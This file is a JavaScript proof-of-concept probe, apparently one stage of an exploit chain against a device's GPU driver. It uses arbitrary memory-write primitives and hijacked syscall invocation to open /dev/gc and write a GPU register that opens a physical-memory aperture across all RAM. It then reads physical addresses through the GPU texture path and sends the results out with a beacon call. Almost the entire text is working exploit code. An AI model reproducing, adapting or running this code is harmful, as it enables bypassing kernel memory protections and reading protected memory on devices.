// probe330 — enable the aperture with the driver's own full-RAM value.
// Kernel init uses [0, 0x22000] transiently. With 128 KiB units that is
// 0x22000 * 0x20000 = 0x440000000 = ~17 GiB, i.e. the whole 16 GiB of RAM;
// 0x66000 would be ~51 GiB (probe327), an invalid window that stalls the GMC.
// LOW is read-only at 1, so the window starts at 0x20000.
//   R1 WRITE_DATA dst_sel=0 0x2986 = 0x22000 (register-write path, P326)
//   R2 TC read 0x64de0004 -> 0x00400000 means identity (vmid0 PT fill)
//   R3 TC read 0x100000   -> plausible low-memory word
//   R4 TC read 0xf800044000 -> still the ring content (sanity)
//   R5 restore 0x2986=0
globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let w1 = -2, f1 = -2, c1 = -2, ptA = 0, frA = -2, ptB = 0, frB = -2, ptC = 0, frC = -2, w2 = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(reg, ctrl) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl || 0);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000); // dst_sel=0 register | confirm
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const F_ = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwriteframe(0x2986, 0x22000); return [F_('wrHigh'), RD('flush'), CL('close'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyframe(0x64de0004, 0x00100002); return [F_('tcA'), RD('readA'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { copyframe(0x00100000, 0x00100002); return [F_('tcB'), RD('readB'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(0x00044000, 0x00100002); return [F_('tcC'), RD('readC'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  regwriteframe(0x2986, 0);
  return [F_('wrRestore'), RD('flush'), CL('close'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); c1 = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3])); return false; }
  if (R === 2) { frA = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); ptA = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 3) { frB = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); ptB = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 4) { frC = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); ptC = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  w2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P330', `fd=${fd}|wr=${w1},${f1},${c1}|A=${frA}/${h(ptA)}|B=${frB}/${h(ptB)}|C=${frC}/${h(ptC)}|restore=${w2}|e${e}`);
}
